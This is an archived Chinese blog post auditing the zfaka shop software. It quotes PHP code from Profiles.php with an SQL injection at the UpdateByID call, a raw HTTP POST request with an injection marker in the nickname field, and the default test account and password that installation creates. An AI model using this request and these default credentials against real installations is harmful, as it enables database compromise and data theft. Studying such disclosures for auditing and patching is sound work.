---
title: zfaka第二处注入
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/a6dc.html
published_at: '2021-08-31'
archived_at: '2026-12-29'
category: 05-code-audit
tags:
- 代码审计
summary: zfaka在安装的时候会新建一个测试帐号43036456@qq.com，密码123456 在文件application/modules/Member/controllers/Profiles.php，profilesajaxAction方法第53行附近存在注入
  public function profilesajaxA...
license: 版权归原作者所有
content_hash: sha256:c303c7c9fe817a28452666b5a6f5648d60873fc597e7d34e19ee31dd3c150f8b
---

> **原文标题**：zfaka第二处注入
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/a6dc.html>
> **发布日期**：2021-08-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

`zfaka`在安装的时候会新建一个测试帐号`[email protected]`，密码`123456`

![image-20210831102548386](./images/01.webp)

![image-20210831102729757](./images/02.webp)

在文件`application/modules/Member/controllers/Profiles.php`，`profilesajaxAction`方法第53行附近存在注入

```php
public function profilesajaxAction()
	{
        if ($this->login==FALSE AND !$this->userid) {
            $data = array('code' => 1000, 'msg' => '请登录');
			Helper::response($data);
        }
		$nickname = $this->getPost('nickname',false);
		$qq = $this->getPost('qq',false);
		$tag = $this->getPost('tag',false);
		$csrf_token = $this->getPost('csrf_token', false);

		$data = array();

		if($nickname AND $csrf_token){
			if ($this->VerifyCsrfToken($csrf_token)) {
				$nickname_string = new \Safe\MyString($nickname);
				$nickname = $nickname_string->trimall()->getValue();

				$qq_string = new \Safe\MyString($qq);
				$qq = $qq_string->trimall()->getValue();

				$this->m_user->UpdateByID(array('nickname'=>$nickname,'qq'=>$qq,'tag'=>$tag),$this->userid);//注入点
				$data = array('code' => 1, 'msg' => '更新成功');
			} else {
                $data = array('code' => 1001, 'msg' => '页面超时，请刷新页面后重试!');
            }
		}else{
			$data = array('code' => 1000, 'msg' => '丢失参数');
		}
		Helper::response($data);
	}
```

数据包

```
POST /member/profiles/profilesajax HTTP/1.1
Host: 10.100.100.139:84
Content-Length: 395
Accept: application/json, text/javascript, */*; q=0.01
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.159 Safari/537.36
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Origin: http://10.100.100.139:84
Referer: http://10.100.100.139:84/member/profiles
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=v8cune5mggdgu7dp036q722c0q
Connection: close

nickname=666777*&qq=43036456&tag=%E8%B5%84%E6%96%99%E7%A9%BA%E7%99%BD%E6%98%AF%E5%A4%A7%E5%B8%85%E9%94%85&csrf_token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJpc3MiOiJodHRwOlwvXC96bGtiLm5ldCIsImF1ZCI6IlJQQyIsImV4cCI6MTYzMDM3OTU5NX0.EyrvVuN4mcHL_h8YXcKoq9XJ0H_cmcD5YainH2XPsCcMMdFZYAfPZxqzSc1ohkbiYxXeVcuGa0Rq_Ea0gyW_1qQuF0pVrjeOz4bRSTr6fI-dHn_wp4k4EKTgCAPpaVmqBgzAdmpyKuar_jlX-04vPfV1SPKe2hqojRjO9LGxBfw
```

![image-20210831110653762](./images/03.webp)

需要注意的是`csrf_token`会过期
